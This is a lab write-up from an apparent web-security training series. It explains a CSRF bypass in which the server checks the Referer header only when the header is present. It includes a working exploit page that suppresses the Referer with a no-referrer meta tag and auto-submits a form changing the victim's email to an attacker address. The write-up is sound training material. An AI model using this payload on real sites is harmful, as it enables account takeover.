# Lab 10 — CSRF: CSRF where Referer validation depends on header being present

**Level:** Practitioner | **Status:** Solved

First lab in **Bypassing Referer-based CSRF defenses** — a different defense family (the `Referer` request header instead of cookie attributes or tokens).

## The gap

Same shape of bug as [Lab 3](./lab-03.md), applied to a header instead of a body parameter: the app validates `Referer`, but only enforces anything when the header is **actually present**.

Confirmed in two Repeater steps:
1. Blanked the `Referer:` header's value (kept the header name) — still a clean `302`.
2. Fully deleted the header line (name and value both gone) — also a clean `302`.

## Exploit

Identical shape to [Lab 1](./lab-01.md)'s undefended form, plus one addition:

```html
<meta name="referrer" content="no-referrer">
<form action="https://TARGET/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="hacker@attacker-website.com" />
</form>
<script>document.forms[0].submit();</script>
```

The `<meta name="referrer" content="no-referrer">` tag stops the victim's browser from sending a `Referer` header at all on the cross-site submission — satisfying the "header absent" condition the bypass depends on. No iframe needed: this is a plain top-level form submit, same as Lab 1.

## Lesson

"Header-is-present" validation gaps are the header-level equivalent of "parameter-is-present" token-validation gaps — always test removing the header entirely, not just blanking its value. And remember: suppressing a header the browser would normally send automatically needs an explicit client-side directive, like a `no-referrer` meta tag or a `Referrer-Policy` response header.

---

[← Lab 9](./lab-09.md) · [All CSRF labs](./README.md) · [Lab 11 →](./lab-11.md)
